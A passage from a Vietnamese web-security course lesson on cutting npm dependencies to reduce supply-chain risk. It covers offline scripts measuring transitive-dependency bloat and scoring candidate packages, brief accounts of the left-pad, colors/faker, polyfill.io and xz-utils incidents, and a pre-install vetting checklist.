<p class="lead">Qua <a href="/courses/web-security/learn?lessonSlug=sec-8-1-npm-audit">Bài 8.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Bài 8.2</a> và <a href="/courses/web-security/learn?lessonSlug=sec-8-3-dependabot">Bài 8.3</a>, bạn đã biết cách đọc cảnh báo <code>npm audit</code>, chặn script <code>postinstall</code> độc hại và tự động hoá cập nhật bằng Dependabot, Renovate cùng SBOM. Bài này đi vào tuyến phòng thủ gốc rễ và hiệu quả nhất trước <strong>A03:2025 Software Supply Chain Failures (Lỗi chuỗi cung ứng phần mềm)</strong> — mục mở rộng từ A06:2021 Vulnerable and Outdated Components: <strong>thu hẹp bề mặt tấn công ngay từ trước khi một gói bước chân vào <code>package.json</code></strong>. Học xong bài này, bạn sẽ tự tay đo độ phình phụ thuộc bắc cầu trên máy mình, chạy bộ chấm điểm tự động hoá phần đo được của việc đánh giá gói, gỡ bỏ một gói nhỏ bỏ hoang gây lỗ hổng Open Redirect trên <code>127.0.0.1</code> để thay bằng <code>new URL()</code> có sẵn của Node.js, vẽ rõ ranh giới khi nào nên tự viết và khi nào tuyệt đối không tự viết, đồng thời áp dụng tư duy tương tự bên Spring Boot.</p>

<h3>1. Vì sao "chỉ cài thêm một gói nhỏ" lại thành cả núi nợ bảo mật?</h3>
<p>Hãy hình dung mỗi dòng bạn thêm vào <code>package.json</code> giống như <strong>đánh thêm một bộ chìa khoá nhà rồi giao cho một nhà thầu — và nhà thầu đó lại tự thuê thêm hai chục thợ phụ bạn chưa từng gặp mặt</strong>. Bạn tưởng mình chỉ thuê một người thay bóng đèn, nhưng thực tế cả hai chục người lạ đang có quyền ra vào cùng một căn phòng. Trong Node.js, thư viện bên thứ ba chạy trong <em>đúng cùng một tiến trình</em> với máy chủ Express của bạn: theo mặc định không hề có hàng rào cách ly (sandbox) nào ngăn một gói tiện ích nhỏ đọc <code>process.env</code>, kết nối cơ sở dữ liệu hay chạm vào tệp trên đĩa.</p>
<p>Cảnh này lặp lại hằng ngày trong đồ án nhóm SWP391 ở trường, lúc đi thực tập OJT lẫn khi làm web cá nhân. 12 giờ đêm gần giờ nộp bài, bạn cần sinh UUID, định dạng ngày giờ tiếng Việt, gọi API HTTP hoặc đệm số 0 trước mã đơn hàng. Bạn sao chép vội lệnh <code>npm install</code> đầu tiên thấy trên mạng hoặc câu trả lời của AI mà không kiểm tra xem Node.js 22+ đã tích hợp sẵn tính năng đó chưa — và gói nhỏ đó kéo theo bao nhiêu tầng thư viện con vào <code>node_modules</code>.</p>
<p><strong>Nếu hôm nay bạn cài một gói nhỏ 20 dòng rồi quên luôn thì sao?</strong> Kể cả mã của nó hôm nay hoàn toàn sạch, hai thứ vẫn âm thầm tích tụ: thứ nhất, mọi <strong>transitive dependency (phụ thuộc bắc cầu — thư viện do thư viện khác kéo theo)</strong> đều mang theo tài khoản tác giả, kho GitHub và các lỗ hổng CVE tương lai của riêng nó; thứ hai, hai năm sau tác giả gốc có thể mệt mỏi và trao quyền xuất bản cho người lạ. Mỗi phụ thuộc thêm vào không phải món quà miễn phí tải một lần là xong — nó là một bản hợp đồng bảo trì và tin cậy dài hạn.</p>

<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Tầng 1 · package.json</span><span class="lz-v">Đúng 1 dòng bạn nhìn thấy khi review: <strong>direct dependency (phụ thuộc trực tiếp)</strong> do bạn chạy <code>npm install</code>.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 2 · node_modules</span><span class="lz-v"><strong>Transitive dependencies (phụ thuộc bắc cầu)</strong> tự kéo vào ở tầng 2, 3, 4 — thường lớn gấp nhiều lần mã nguồn do chính bạn viết.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 3 · Con người &amp; CI</span><span class="lz-v">Mọi tài khoản maintainer (người bảo trì), token npm, tên miền và pipeline build của cả cái cây đó đều nằm trong vùng tin cậy của bạn.</span></div>
<div class="lz-layer"><span class="lz-k">Tầng 4 · Quyền chạy thật</span><span class="lz-v">Khi chạy trong tiến trình Node.js (hoặc lúc cài đặt), mã ở bất kỳ tầng nào đều chia sẻ quyền đọc <code>process.env</code>, mở kết nối mạng và đọc đĩa.</span></div>
</div>

<div class="note-ct"><strong>Liên hệ từ sự cố thật của một dự án sinh viên đang chạy production:</strong> Trong một dự án sinh viên thật, việc giữ hai bản logic rời nhau đã gây lệch quy tắc bảo mật ngay ngoài thực tế (app kiểm mật khẩu 8 ký tự trong khi máy chủ đòi 12 ký tự; và hai đường tải file ký sẵn không đi qua chung chốt kiểm <code>assertSafeUploadType</code>). Khi bạn cài tràn lan nhiều thư viện làm cùng một việc — ví dụ cùng một backend nhưng chỗ dùng <code>axios</code>, chỗ dùng <code>node-fetch</code>, chỗ lại dùng <code>fetch</code> có sẵn — bạn tự tạo ra đúng kẽ hở y hệt: cấu hình timeout, chốt chống SSRF hay header xác thực được gắn ở một đường rồi bị bỏ quên ở đường kia. Càng ít mảnh ghép dư thừa thì càng ít điểm mù.</div>

<p>Hãy đo trực tiếp "tảng băng chìm" này bằng một chương trình chạy hoàn toàn ngoại tuyến. Script dưới đây dùng một đồ thị phụ thuộc mẫu cục bộ để so sánh hai cách làm cho cùng 4 nhu cầu quen thuộc (gọi HTTP, định dạng ngày giờ, sinh UUID, kiểm tra số chẵn): cài 4 gói nhỏ theo thói quen so với dùng API tích hợp sẵn của Node.js. Giải thích nhanh cú pháp: <code>new Set(...)</code> lưu tập hợp các phần tử không trùng lặp, còn hàm <code>collectTransitive</code> dùng mảng <code>stack</code> để duyệt sâu (DFS) gom toàn bộ gói con trong đồ thị.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-4-it-phu-thuoc/01-dependency-tree-explosion.mjs</span>
<span class="tok-comment">// So sánh diện tích bề mặt tấn công: cài 4 gói nhỏ theo thói quen vs dùng API có sẵn của Node.js.</span>
import crypto from 'node:crypto';

<span class="tok-comment">// Đồ thị phụ thuộc giả lập (dữ liệu cục bộ, không kết nối mạng)</span>
const registryGraph = {
  'http-client-pro': {
    maintainer: 'dev-alpha',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['mini-agent', 'header-tools', 'retry-box'],
  },
  'mini-agent': {
    maintainer: 'net-utils',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['tls-helper', 'dns-cache-lite'],
  },
  'header-tools': {
    maintainer: 'web-bits',
    license: 'ISC',
    hasInstallScript: false,
    deps: ['case-norm'],
  },
  'retry-box': {
    maintainer: 'async-fan',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['backoff-calc'],
  },
  'tls-helper': {
    maintainer: 'cert-solo',
    license: 'Apache-2.0',
    hasInstallScript: true, <span class="tok-comment">// Rủi ro postinstall ẩn sâu ở tầng 3</span>
    deps: [],
  },
  'dns-cache-lite': {
    maintainer: 'cache-ops',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['lru-tiny'],
  },
  'lru-tiny': {
    maintainer: 'solo-2019',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'case-norm': {
    maintainer: 'str-hobby',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'backoff-calc': {
    maintainer: 'math-bits',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'pretty-date-mini': {
    maintainer: 'date-maker',
    license: 'GPL-3.0', <span class="tok-comment">// Rủi ro giấy phép copyleft</span>
    hasInstallScript: false,
    deps: ['tz-table-pack', 'pad-two'],
  },
  'tz-table-pack': {
    maintainer: 'tz-hobby',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'pad-two': {
    maintainer: 'micro-author',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'quick-uuid-v4': {
    maintainer: 'id-gen',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['rand-bytes-shim'],
  },
  'rand-bytes-shim': {
    maintainer: 'legacy-shim',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
  'is-even-ish': {
    maintainer: 'tiny-pkg-co',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['is-odd-ish'],
  },
  'is-odd-ish': {
    maintainer: 'tiny-pkg-co',
    license: 'MIT',
    hasInstallScript: false,
    deps: ['is-number-ish'],
  },
  'is-number-ish': {
    maintainer: 'num-check',
    license: 'MIT',
    hasInstallScript: false,
    deps: [],
  },
};

function collectTransitive(directDeps) {
  const visited = new Set();
  const stack = [...directDeps];
  while (stack.length &gt; 0) {
    const pkg = stack.pop();
    if (visited.has(pkg) || !registryGraph[pkg]) continue;
    visited.add(pkg);
    for (const child of registryGraph[pkg].deps) {
      stack.push(child);
    }
  }
  return [...visited];
}

const directDeps = ['http-client-pro', 'pretty-date-mini', 'quick-uuid-v4', 'is-even-ish'];
const allInstalled = collectTransitive(directDeps);
const maintainers = new Set(allInstalled.map((p) =&gt; registryGraph[p].maintainer));
const installScripts = allInstalled.filter((p) =&gt; registryGraph[p].hasInstallScript);
const copyleftLicenses = allInstalled.filter((p) =&gt; registryGraph[p].license.startsWith('GPL'));

console.log('=== PHUONG AN A: Cai 4 goi nho theo thoi quen ===');
console.log('Direct dependencies in package.json:', directDeps.length);
console.log('Total packages installed (with transitive):', allInstalled.length);
console.log('Distinct maintainers you must trust:', maintainers.size);
console.log('Hidden install scripts:', installScripts.join(', ') || 'none');
console.log('Copyleft (GPL) licenses found:', copyleftLicenses.join(', ') || 'none');

console.log('&#92;n=== PHUONG AN B: Dung API tich hop san cua Node.js ===');
const uuid = crypto.randomUUID();
const formattedDate = new Intl.DateTimeFormat('vi-VN', {
  dateStyle: 'short',
  timeStyle: 'medium',
  timeZone: 'Asia/Ho_Chi_Minh',
}).format(new Date('2026-12-01T06:30:00Z'));
const paddedId = String(42).padStart(6, '0');
const isEven = (n) =&gt; Number.isInteger(n) &amp;&amp; n % 2 === 0;

console.log('Direct dependencies:', 0, '| Total packages:', 0, '| Maintainers:', 0);
console.log('crypto.randomUUID() length:', uuid.length, '| format v4 valid:', /^[0-9a-f-]{36}$/.test(uuid));
console.log('Intl.DateTimeFormat:', formattedDate);
console.log('String.padStart(6, "0"):', paddedId);
console.log('isEven(42):', isEven(42), '| isEven(7):', isEven(7));</code></pre>
<div class="out">=== PHUONG AN A: Cai 4 goi nho theo thoi quen ===
Direct dependencies in package.json: 4
Total packages installed (with transitive): 17
Distinct maintainers you must trust: 16
Hidden install scripts: tls-helper
Copyleft (GPL) licenses found: pretty-date-mini

=== PHUONG AN B: Dung API tich hop san cua Node.js ===
Direct dependencies: 0 | Total packages: 0 | Maintainers: 0
crypto.randomUUID() length: 36 | format v4 valid: true
Intl.DateTimeFormat: 13:30:00 1/12/26
String.padStart(6, "0"): 000042
isEven(42): true | isEven(7): false</div>

<p>Nhìn hai kết quả cạnh nhau: chỉ 4 dòng trông vô hại trong <code>package.json</code> đã nở thành <strong>17 gói cài vào máy</strong> thuộc <strong>16 người bảo trì khác nhau</strong>, giấu sẵn một script cài đặt ở tầng 3 (<code>tls-helper</code>) và dính thêm một giấy phép <code>GPL-3.0</code>. Trong khi đó, Phương án B giải quyết đúng 4 nhu cầu ấy với <strong>0 gói ngoài</strong> và 0 người lạ nào trong vùng tin cậy của bạn.</p>

<h3>2. Góc kẻ xấu: bốn sự cố thật chứng minh gói nhỏ hay gói bị lãng quên cũng đánh sập hệ thống lớn</h3>
<p>Kẻ tấn công hiếm khi dại dột chèn cửa hậu trực tiếp vào Express, PostgreSQL hay nhân Linux nơi hàng trăm kỹ sư soi từng dòng commit. Hắn đi tìm mắt xích yếu nhất: một gói tiện ích tí hon, một tên miền cũ bị bỏ quên, hoặc một người bảo trì đơn độc đã kiệt sức nằm sâu trong cây phụ thuộc của hàng nghìn dự án. Bốn sự cố có nguồn xác thực dưới đây phơi bày đủ bốn mặt rủi ro:</p>
<ul>
<li><strong><code>left-pad</code> (tháng 3/2016, npm) — 11 dòng code đánh sập hàng nghìn bản build toàn cầu.</strong> Sau tranh chấp nhãn hiệu quanh tên gói <code>kik</code>, tác giả đã gỡ toàn bộ các gói của mình khỏi npm, bao gồm gói siêu nhỏ <code>left-pad</code> dài vỏn vẹn khoảng 11 dòng (chỉ làm mỗi việc đệm ký tự vào đầu chuỗi). Vì các công cụ trụ cột như Babel và React phụ thuộc gián tiếp vào nó, pipeline CI của hàng nghìn công ty gãy đồng loạt. Đội ngũ npm phải can thiệp khôi phục gói và siết chính sách gỡ gói (unpublish). Bài học: kể cả khi không hề có mã độc, lệ thuộc vào một micro-package (gói siêu nhỏ) vẫn là rủi ro nghiêm trọng về <strong>tính sẵn sàng (availability)</strong> — và ngày nay JavaScript đã có sẵn <code>String.prototype.padStart()</code>.</li>
<li><strong><code>colors</code> và <code>faker</code> (tháng 1/2022, npm) — "protestware" (mã phản kháng) từ chính tác giả hợp pháp.</strong> Không hề có hacker bên ngoài xâm nhập. Chính tác giả gốc của hai thư viện cực kỳ phổ biến đã cố ý đẩy các phiên bản phá hoại (<code>colors@1.4.1</code>, <code>1.4.2</code>, <code>1.4.44-liberty-2</code> và <code>faker@6.6.6</code>) để phản đối các tập đoàn dùng mã nguồn mở miễn phí. Hai gói làm hai việc khác nhau: các bản phá hoại của <code>colors</code> chèn <strong>vòng lặp vô hạn</strong> in chữ vô nghĩa, làm treo mọi app nạp nó; còn <code>faker@6.6.6</code> là bản mà tác giả đã <strong>xoá rỗng mã của chính thư viện đó</strong>. Không gói nào xoá mã nguồn của dự án cài nó. Các dự án để dải phiên bản lỏng (<code>^</code>) lập tức treo cứng sau một đêm. Bài học: bạn không chỉ tin vào kỹ năng bảo mật của tác giả mà còn đang đặt cược vào thiện chí lâu dài của họ.</li>
<li><strong><code>polyfill.io</code> (tháng 6/2024, Sansec / Cloudflare / Google) — bán tên miền của dịch vụ hỗ trợ trình duyệt cũ.</strong> Suốt nhiều năm, rất nhiều website nhúng một thẻ <code>&lt;script&gt;</code> trỏ tới <code>cdn.polyfill.io</code> để bổ sung tính năng JavaScript hiện đại cho trình duyệt đời cũ. Khi tên miền bị bán sang công ty mới (Funnull), mã JavaScript trả về bị chỉnh sửa để chèn mã độc chuyển hướng người dùng di động trên hàng trăm nghìn trang web — trớ trêu ở chỗ các trình duyệt hiện đại từ lâu đã không còn cần phần lớn các polyfill đó nữa. Cloudflare và Fastly phải dựng bản sao thay thế an toàn còn Google cảnh báo chủ trang gỡ bỏ. Bài học: mọi phụ thuộc ngoài bạn không định kỳ rà và cắt bỏ đều có thể đổi chủ âm thầm bất cứ lúc nào (giống vụ chuyển quyền <code>event-stream</code> năm 2018 ở <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Bài 8.2</a>).</li>
<li><strong><code>xz-utils</code> (<code>CVE-2024-3094</code>, tháng 3/2024, CVSS 10.0) — lời cảnh tỉnh kinh điển về "bus factor = 1".</strong> Dù <code>xz-utils</code> là thư viện nén viết bằng C trên Linux chứ không phải gói npm, bài học của nó đúng cho mọi hệ sinh thái phần mềm. Một tài khoản ẩn danh đã kiên nhẫn gửi bản vá suốt hơn hai năm và gây áp lực tâm lý lên một người bảo trì đơn độc đang kiệt sức để giành quyền đồng bảo trì, rồi tuồn cửa hậu tinh vi vào gói phát hành <code>5.6.0</code> và <code>5.6.1</code> nhắm vào OpenSSH trên Linux. Bài học: thư viện quan trọng mà <strong>bus factor (hệ số xe buýt — số người chỉ cần vắng mặt là dự án đứng hình)</strong> bằng 1 là mục tiêu ưa thích của những kẻ tấn công kiên nhẫn.</li>
</ul>

<h3>3. Bảy tiêu chí đánh giá một gói TRƯỚC KHI gõ npm install</h3>
<p>Trước khi đưa bất kỳ gói mới nào vào web cá nhân, đồ án trường hay dự án thực tập OJT, hãy dành đúng 3 phút soi qua 7 tiêu chí đánh giá (vetting checklist) sau:</p>
<ol>
<li><strong>Tính cần thiết (Necessity):</strong> Nền tảng Node.js 20/22+, JavaScript chuẩn hoặc một thư viện đã có sẵn trong <code>package.json</code> của bạn có giải quyết gọn được việc này không?</li>
<li><strong>Độ rộng cây phụ thuộc (Dependency footprint):</strong> Gói kéo theo bao nhiêu phụ thuộc trực tiếp và bắc cầu? Một tiện ích 0 phụ thuộc dễ kiểm soát hơn rất nhiều so với gói tiện ích kéo theo 40 gói con.</li>
<li><strong>Nhịp bảo trì &amp; Bus factor (Maintenance &amp; bus factor):</strong> Xem lần phát hành gần nhất, lịch sử commit, cách phản hồi issue và số lượng maintainer đang hoạt động. Cẩn trọng cả hai thái cực: gói bỏ hoang 5 năm không ai vá lỗi <em>lẫn</em> gói mới tạo hôm qua chưa có lịch sử kiểm chứng.</li>
<li><strong>Kịch bản cài đặt &amp; chứng thực nguồn gốc (Lifecycle scripts &amp; provenance):</strong> Kiểm xem gói có khai báo <code>preinstall</code>/<code>install</code>/<code>postinstall</code> không (xem lại <a href="/courses/web-security/learn?lessonSlug=sec-8-2-goi-doc">Bài 8.2</a>) và bản phát hành có huy hiệu <strong>npm provenance (chứng thực xuất xứ)</strong> gắn chữ ký mật mã Sigstore chứng minh gói được build thẳng từ CI công khai (GitHub Actions / GitLab CI) hay không. <strong>Nhớ giới hạn:</strong> provenance chỉ chứng minh gói được build từ commit và lượt CI nào, không chứng minh mã đó sạch. Tác giả độc hại, hoặc kẻ đã chiếm được pipeline CI, vẫn tạo được provenance hoàn toàn hợp lệ, nên có huy hiệu không thay được các bước kiểm còn lại.</li>
<li><strong>Lịch sử lỗ hổng (Vulnerability track record):</strong> Tra nhanh trên GitHub Advisory Database hoặc OSV. Một thư viện lớn từng có CVE không hẳn là xấu — điều quan trọng là tác giả có vá nhanh và công bố minh bạch hay để ngỏ kéo dài.</li>
<li><strong>Uy tín &amp; khớp chính tả tên gói (Reputation &amp; name verification):</strong> Kiểm đúng từng ký tự tên gói (chống typosquatting và slopsquatting do AI bịa tên), đảm bảo trang npm trỏ về đúng tổ chức GitHub thật, và lượt tải phù hợp với tuổi đời dự án.</li>
<li><strong>Tính tương thích giấy phép (Licence compatibility):</strong> Kiểm loại giấy phép mã nguồn mở. Các giấy phép mở thoáng (<code>MIT</code>, <code>Apache-2.0</code>, <code>BSD-2-Clause</code>, <code>BSD-3-Clause</code>, <code>ISC</code>) thường an toàn cho sản phẩm thương mại đóng mã nguồn; ngược lại giấy phép <strong>copyleft</strong> chặt (<code>GPL</code>, <code>AGPL</code>) có thể kéo theo nghĩa vụ pháp lý phải công khai mã nguồn sản phẩm của bạn nếu nhúng sai cách — đây là lỗi bị chặn ngay khi đi làm công ty.</li>
</ol>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Chốt đúng nhu cầu</span><span class="lz-d">Ghi rõ 1–2 việc cụ thể cần làm (ví dụ phân tích URL hay sinh UUID), tránh tìm thư viện "làm được mọi thứ".</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Kiểm đồ có sẵn trước</span><span class="lz-d">Tra module tích hợp sẵn của Node.js (<code>node:crypto</code>, <code>node:url</code>, <code>node:test</code>, <code>fetch</code>, <code>Intl</code>) và các gói đã nằm trong <code>package.json</code>.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Phân vùng rủi ro</span><span class="lz-d">Là tiện ích đơn giản (có thể tự viết gọn) hay bài toán bảo mật/phân tích phức tạp (mật mã, lọc HTML, OAuth — bắt buộc dùng thư viện chuẩn)?</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Soi 7 tiêu chí gói</span><span class="lz-d">Kiểm số gói bắc cầu, bus factor, lifecycle scripts, npm provenance, CVE chưa vá, chính tả tên gói và giấy phép.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Giải trình &amp; khoá</span><span class="lz-d">Ghi ngắn lý do thêm gói trong mô tả PR, commit <code>package-lock.json</code> và gỡ luôn gói cũ nó thay thế (nếu có).</span></div>
</div>

<p>Trong dự án thật, bạn có thể soi gói trước khi cài bằng các lệnh CLI có sẵn của npm (đoạn lệnh này truy vấn registry thật nên chỉ in minh hoạ không kèm <code>.out</code>; script bên dưới chấm ngoại tuyến phần đo được của checklist):</p>

<pre><code class="language-bash"><span class="tok-comment"># Soi metadata, phụ thuộc trực tiếp, scripts, giấy phép và maintainer TRƯỚC KHI cài</span>
npm view &lt;package-name&gt; version license dependencies scripts maintainers time.modified

<span class="tok-comment"># Xem trước mà không cài (mức độ liệt kê khác nhau giữa các phiên bản npm)</span>
npm install &lt;package-name&gt; --dry-run --verbose

<span class="tok-comment"># Cách chắc chắn để thấy cả cây: giải phụ thuộc trong thư mục tạm, không chạy script, đọc lockfile</span>
d=&#36;(mktemp -d) &amp;&amp; cd "&#36;d" &amp;&amp; npm init -y
npm install &lt;package-name&gt; --package-lock-only --ignore-scripts
npm ls --all --package-lock-only

<span class="tok-comment"># Xác minh chữ ký registry và chứng thực provenance của các gói đang cài</span>
npm audit signatures

<span class="tok-comment"># Tìm các gói khai báo trong package.json nhưng không còn chỗ nào import trong mã nguồn</span>
npx knip</code></pre>

<p>Hãy chạy bộ chấm điểm cục bộ dưới đây. Nó chỉ tự động hoá <strong>phần đo được</strong> của checklist, gồm 8 luật: cảnh báo High/Critical chưa vá, lifecycle scripts, giấy phép, số gói bắc cầu, tuổi bản phát hành, số maintainer, provenance và lượt tải tuần. Nó <strong>không</strong> kiểm tính cần thiết, cũng không kiểm đúng chính tả tên gói và uy tín kho: hai việc đó bạn phải làm tay. Về lịch sử lỗ hổng, nó chỉ xét cảnh báo còn chưa vá, không xét tác giả từng vá nhanh hay chậm. Vì vậy <code>no automated flags</code> nghĩa là “script không thấy gì”, chưa phải “an toàn”. <strong>Lưu ý:</strong> ba đối tượng trong <code>candidatePackages</code> là dữ liệu mẫu ngoại tuyến mô phỏng thông tin tổng hợp từ <code>npm view</code> và cơ sở dữ liệu cảnh báo, giúp bài thí nghiệm chạy nhanh và không cần mạng.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-8-4-it-phu-thuoc/02-vet-package-score.mjs</span>
<span class="tok-comment">// Tự động hoá PHẦN ĐO ĐƯỢC của việc vet gói (8 luật, chạy cục bộ).</span>
<span class="tok-comment">// Tính cần thiết và đúng tên/uy tín kho GitHub vẫn phải kiểm bằng tay.</span>

const ALLOWED_LICENSES = new Set(['MIT', 'Apache-2.0', 'BSD-2-Clause', 'BSD-3-Clause', 'ISC']);

<span class="tok-comment">// Dữ liệu metadata mẫu mô phỏng thông tin tổng hợp từ npm view / registry (cục bộ, không gọi mạng)</span>
const candidatePackages = [
  {
    name: 'zod-like-validator',
    transitiveDeps: 0,
    monthsSinceLastRelease: 2,
    maintainersCount: 4,
    hasLifecycleScripts: false,
    hasProvenance: true,
    unpatchedHighOrCritical: 0,
    weeklyDownloads: 4200000,
    license: 'MIT',
  },
  {
    name: 'legacy-slug-helper',
    transitiveDeps: 18,
    monthsSinceLastRelease: 54,
    maintainersCount: 1,
    hasLifecycleScripts: false,
    hasProvenance: false,
    unpatchedHighOrCritical: 0,
    weeklyDownloads: 15000,
    license: 'MIT',
  },
  {
    name: 'fast-env-boost',
    transitiveDeps: 29,
    monthsSinceLastRelease: 0,
    maintainersCount: 1,
    hasLifecycleScripts: true,
    hasProvenance: false,
    unpatchedHighOrCritical: 1,
    weeklyDownloads: 38,
    license: 'AGPL-3.0',
  },
];

function evaluatePackage(pkg) {
  let score = 100;
  const flags = [];

  if (pkg.unpatchedHighOrCritical &gt; 0) {
    score -= 40;
    flags.push('CRITICAL: has unpatched High/Critical advisory');
  }
  if (pkg.hasLifecycleScripts) {
    score -= 25;
    flags.push('HIGH: declares preinstall/postinstall script');
  }
  if (!ALLOWED_LICENSES.has(pkg.license)) {
    score -= 20;
    flags.push('LEGAL: license ' + pkg.license + ' not on allowlist');
  }
  if (pkg.transitiveDeps &gt; 15) {
    score -= 15;
    flags.push('BLOAT: ' + pkg.transitiveDeps + ' transitive dependencies');
  }
  if (pkg.monthsSinceLastRelease &gt; 24) {
    score -= 15;
    flags.push('STALE: last release was ' + pkg.monthsSinceLastRelease + ' months ago');
  }
  if (pkg.maintainersCount &lt;= 1) {
    score -= 10;
    flags.push('BUS_FACTOR: single maintainer');
  }
  if (!pkg.hasProvenance) {
    score -= 5;
    flags.push('SUPPLY_CHAIN: no npm provenance signature');
  }
  if (pkg.weeklyDownloads &lt; 500) {
    score -= 10;
    flags.push('LOW_ADOPTION: only ' + pkg.weeklyDownloads + ' weekly downloads');
  }

  score = Math.max(0, score);
  const verdict =
    pkg.unpatchedHighOrCritical &gt; 0 || score &lt; 50
      ? 'REJECT'
      : score &lt; 80
        ? 'REVIEW_CAREFULLY'
        : 'APPROVE';

  return { name: pkg.name, score, verdict, flags };
}

for (const pkg of candidatePackages) {
  const result = evaluatePackage(pkg);
  console.log('Package: ' + result.name);
  console.log('  Score: ' + result.score + '/100 -&gt; Verdict: ' + result.verdict);
  if (result.flags.length === 0) {
    console.log('  Flags: no automated flags');
  } else {
    for (const flag of result.flags) {
      console.log('  - ' + flag);
    }
  }
}</code></pre>
<div class="out">Package: zod-like-validator
  Score: 100/100 -&gt; Verdict: APPROVE
  Flags: no automated flags
Package: legacy-slug-helper
  Score: 55/100 -&gt; Verdict: REVIEW_CAREFULLY
  - BLOAT: 18 transitive dependencies
  - STALE: last release was 54 months ago
  - BUS_FACTOR: single maintainer
  - SUPPLY_CHAIN: no npm provenance signature
Package: fast-env-boost
  Score: 0/100 -&gt; Verdict: REJECT
  - CRITICAL: has unpatched High/Critical advisory
  - HIGH: declares preinstall/postinstall script
  - LEGAL: license AGPL-3.0 not on allowlist
  - BLOAT: 29 transitive dependencies
  - BUS_FACTOR: single maintainer
  - SUPPLY_CHAIN: no npm provenance signature
  - LOW_ADOPTION: only 38 weekly downloads</div>

<p>Để ý gói <code>legacy-slug-helper</code>: nó có <strong>0 CVE công khai</strong> nhưng vẫn rơi vào mức <code>REVIEW_CAREFULLY</code> (55/100). Đây là bước chuyển tư duy rất quan trọng: <code>npm audit</code> báo "0 vulnerabilities" chỉ có nghĩa là chưa ai công bố cảnh báo — nó không bảo đảm gói đó chưa bị bỏ hoang 4,5 năm với 18 phụ thuộc bắc cầu và chỉ một người giữ tài khoản.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — tưởng chuyển gói vào <code>devDependencies</code> hoặc xoá dòng <code>import</code> là hết rủi ro.</strong> Thứ nhất, gói nằm trong <code>devDependencies</code> vẫn chạy trên laptop của bạn và trên máy chủ build CI — đúng nơi chứa file <code>.env</code>, khoá SSH và token deploy. Thứ hai, xoá dòng <code>import foo from 'foo'</code> nhưng quên xoá <code>foo</code> trong <code>package.json</code> khiến gói vẫn nằm nguyên trong <code>node_modules</code> và <code>package-lock.json</code>, script cài đặt lẫn cảnh báo lỗ hổng vẫn còn nguyên. Luôn gỡ hẳn gói thừa bằng <code>npm uninstall &lt;pkg&gt;</code> rồi commit lại lockfile.</p></div>

<h3>4. Tự viết khi nào — và TUYỆT ĐỐI KHÔNG TỰ VIẾT khi nào?</h3>
<p>"Ít phụ thuộc" <strong>KHÔNG CÓ NGHĨA LÀ</strong> cái gì cũng tự viết từ con số 0. Tự viết sai một hàm băm mật khẩu, bộ kiểm tra JWT hay bộ lọc HTML bằng regex còn nguy hiểm gấp nhiều lần cài một thư viện chuẩn ngành. Kỹ năng thật của lập trình viên bảo mật là phân biệt rành mạch ba vùng dưới đây:</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Vùng Xanh — Dùng API tích hợp sẵn của Node.js / Chuẩn Web (0 phụ thuộc thêm)</div><div class="lz-nsub"><code>fetch</code> + <code>AbortSignal.timeout()</code>, <code>new URL()</code>, <code>crypto.randomUUID()</code>, <code>crypto.timingSafeEqual()</code>, <code>crypto.scryptSync()</code>, <code>structuredClone()</code>, <code>Intl.DateTimeFormat</code>, <code>fs.rmSync</code>, <code>util.parseArgs()</code>, <code>node:test</code>.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Vùng Vàng — Tự viết gọn 5–30 dòng (+ viết unit test)</div><div class="lz-nsub">Các hàm tiện ích nghiệp vụ nhỏ, trường hợp biên rõ ràng và dễ test hết: hàm <code>pick(obj, allowedFields)</code> chống Mass Assignment (<a href="/courses/web-security/learn?lessonSlug=sec-3-3-mass-assignment">Bài 3.3</a>), kiểm chuyển hướng cùng origin bằng <code>new URL()</code> (ngắn nhưng có bẫy thật, xem mục 5), định dạng tiền VNĐ, đệm chuỗi hay tạo slug đơn giản.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Vùng Đỏ — TUYỆT ĐỐI KHÔNG tự viết; dùng thư viện chuẩn đã qua kiểm định</div><div class="lz-nsub">Thuật toán mật mã, băm mật khẩu (<code>argon2</code> / <code>bcrypt</code> hoặc <code>scrypt</code> có sẵn trong <code>node:crypto</code> — <a href="/courses/web-security/learn?lessonSlug=sec-4-1-mat-khau">Bài 4.1</a>), ký &amp; xác minh JWT (<code>jose</code> — <a href="/courses/web-security/learn?lessonSlug=sec-4-3-jwt">Bài 4.3</a>), làm sạch HTML chống XSS (<code>DOMPurify</code> / <code>sanitize-html</code> — <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>), bộ phân tích PDF/XML/ảnh phức tạp, driver CSDL và giao thức OAuth/OIDC đầy đủ.</div></div></div>
</div>

<p>Trước khi cài một gói tiện ích nhỏ trong Node.js hiện đại, hãy đối chiếu bảng thay thế nhanh này trước:</p>

<table>
<thead>
